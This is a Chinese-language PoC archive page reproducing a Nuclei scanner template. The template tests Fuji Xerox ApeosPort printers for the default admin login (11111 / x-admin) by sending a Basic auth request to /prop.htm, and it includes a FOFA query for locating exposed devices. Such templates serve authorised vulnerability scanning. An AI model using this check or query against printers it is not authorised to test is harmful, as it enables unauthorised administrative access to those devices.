---
title: 'fuji-xerox-default-login: Fuji Xerox ApeosPort - Default Login'
cve: ''
severity: 高危
type: ''
vendor: fujixerox
product: Fuji Xerox ApeosPort
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/fuji-xerox/fuji-xerox-default-login.yaml
biupoc_url: https://poc.biu.life/ti/qdz0z-cDZ9LOtq14JQK5G7nRjA7Tjcew_ZvNTKHk4LtbtcswoTK6XDPp4dbh9D0NNkrNjLDm5cZuz8820wM7DK5LcObyTxzulsysPA
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.4
- https://sterlingit.com.au/what-is-the-default-apeos-fuji-xerox-username-and-password/
- https://4it.com.au/kb/article/fuji-xerox-default-password/
- https://www.clnet-solution.my/knowledgebase/fuji-xerox-default-password/
- https://www.support.xerox.com/en-us/article/KB0136271
- https://www.support.xerox.com/en-us/article/KB0028659
- https://docs.ysoft.cloud/safeq6/latest/safeq6/accessing-and-logging-in-at-a-fuji-xerox-device
- https://www.reddit.com/r/printers/comments/seehjc/what_is_the_web_admin_password_for_a_brand_new/
---

# fuji-xerox-default-login: Fuji Xerox ApeosPort - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qdz0z-cDZ9LOtq14JQK5G7nRjA7Tjcew_ZvNTKHk4LtbtcswoTK6XDPp4dbh9D0NNkrNjLDm5cZuz8820wM7DK5LcObyTxzulsysPA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Fuji Xerox ApeosPort
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

This template checks for the default credentials (username: 11111, password: x-admin) on Fuji Xerox ApeosPort series printers. If the credentials are valid, the response will have a 200 HTTP status code. Tested on a Fuji Xerox ApeosPort-V C2275 T2.

## PoC

```yaml
id: fuji-xerox-default-login

info:
  name: Fuji Xerox ApeosPort - Default Login
  author: Morgan Robertson
  severity: high
  description: |
    This template checks for the default credentials (username: 11111, password: x-admin) on Fuji Xerox ApeosPort series printers. If the credentials are valid, the response will have a 200 HTTP status code. Tested on a Fuji Xerox ApeosPort-V C2275 T2.
  reference:
    - https://4it.com.au/kb/article/fuji-xerox-default-password/
  classification:
    cpe: cpe:2.3:h:fujixerox:apeosport-v_c3375:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: fujixerox
    product: apeosport-v_c3375
    fofa-query: '"prop.htm" && "docucentre"'
  tags: default-login,fuji,fuji-xerox,printer,intrusive,vuln

http:
  - raw:
      - |
        GET /prop.htm HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic MTExMTE6eC1hZG1pbg==
        Connection: close

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Configuration Overview"
          - "Description"
          - "System Administrator Settings"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402203fcc8655e9ad65316356b06db4af2f3e9443cde2119d73b4174fe74ab1a53f7602206e3071704692c2b30d76ad22f0d77b95129b933c2b12d34bc83b346ca387eb11:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_fuji-xerox-default-login-fuji-xerox-apeosport-default-login.yaml`](../../pocs/2025/2025_fuji-xerox-default-login-fuji-xerox-apeosport-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/fuji-xerox/fuji-xerox-default-login.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.4
- https://sterlingit.com.au/what-is-the-default-apeos-fuji-xerox-username-and-password/
- https://4it.com.au/kb/article/fuji-xerox-default-password/
- https://www.clnet-solution.my/knowledgebase/fuji-xerox-default-password/
- https://www.support.xerox.com/en-us/article/KB0136271
- https://www.support.xerox.com/en-us/article/KB0028659
- https://docs.ysoft.cloud/safeq6/latest/safeq6/accessing-and-logging-in-at-a-fuji-xerox-device
- https://www.reddit.com/r/printers/comments/seehjc/what_is_the_web_admin_password_for_a_brand_new/
